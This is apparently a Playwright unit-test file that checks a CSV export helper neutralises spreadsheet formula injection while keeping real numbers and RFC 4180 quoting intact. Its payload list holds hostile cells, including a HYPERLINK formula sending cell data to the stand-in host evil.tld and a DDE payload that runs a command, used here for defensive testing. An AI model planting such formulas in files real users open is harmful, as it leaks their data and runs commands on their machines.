import { test, expect } from '@playwright/test';

import { toCsv } from '../../lib/utils/csv';

/**
 * CSV export must not hand a spreadsheet an executable formula (OWASP CSV
 * injection).
 *
 * `/history` exports `task`, `agent_name` and `endpoint` straight from
 * `/v1/swarm/logs`, and all three are whatever the API caller sent. A value
 * beginning `=`, `+`, `-`, `@`, tab or CR is evaluated by Excel, LibreOffice
 * and Google Sheets when the file is opened; RFC 4180 quoting does not help,
 * because the quotes are consumed while the cell is parsed.
 *
 * Pure-function tests — no page, no network. Run without booting the dev
 * server: `pnpm test:unit`.
 */

// One payload per trigger character in FORMULA_LEAD_RE, so dropping any of
// them from the pattern fails a test rather than passing silently.
const PAYLOADS: Array<[label: string, value: string]> = [
  ['equals', '=HYPERLINK("http://evil.tld?x="&A1,"click")'],
  ['plus', '+1+1'],
  ['minus', '-1-1'],
  ['at', '@SUM(A1:A9)'],
  ['tab', '\tSUM(A1:A9)'],
  ['carriage return', '\rSUM(A1:A9)'],
  ['dde', "=cmd|'/c calc'!A0"],
  // The next three are the cases a `Number.isFinite(Number(s))` exemption let
  // through. Number() trims whitespace, so "\t5" and "\r5" parsed finite
  // despite leading with a trigger; "+1e5" parsed finite and Excel rewrote
  // the cell to 100000. A payload like "\tSUM(...)" does not catch this —
  // it is NaN, so even the old check neutralised it.
  ['tab before a number', '\t5'],
  ['carriage return before a number', '\r5'],
  ['exponent', '+1e5'],
];

test.describe('toCsv formula neutralisation', () => {
  for (const [label, value] of PAYLOADS) {
    test(`neutralises a ${label} lead`, () => {
      const csv = toCsv(['agent_name'], [[value]]);
      const cell = csv.split('\r\n')[1];

      // The apostrophe must be the first thing in the cell, inside the quotes
      // when the value also needs RFC 4180 quoting.
      const inner = cell.startsWith('"') ? cell.slice(1) : cell;
      expect(inner.startsWith("'")).toBe(true);

      // And nothing a spreadsheet would evaluate may lead the cell.
      expect(/^"?[=+\-@\t\r]/.test(cell)).toBe(false);
    });
  }

  test('genuine numbers stay numeric so SUM keeps working', () => {
    // A naive guard prefixes anything leading with `-`, turning a cost column
    // into text. Grouped thousands are numbers to a spreadsheet too.
    const csv = toCsv(
      ['cost'],
      [['-3'], ['-3.5'], ['+42'], ['-1,234.56'], ['0']],
    );
    const cells = csv.split('\r\n').slice(1);

    expect(cells[0]).toBe('-3');
    expect(cells[1]).toBe('-3.5');
    expect(cells[2]).toBe('+42');
    expect(cells[3]).toBe('"-1,234.56"'); // quoted for the comma, not prefixed
    expect(cells[4]).toBe('0');
    for (const cell of cells) expect(cell.includes("'")).toBe(false);
  });

  test('RFC 4180 escaping is unchanged', () => {
    const csv = toCsv(
      ['a', 'b', 'c'],
      [['has,comma', 'has"quote', 'has\nnewline']],
    );
    const row = csv.split('\r\n')[1];

    expect(row).toContain('"has,comma"');
    expect(row).toContain('"has""quote"');
    expect(row).toContain('"has\nnewline"');
  });
});
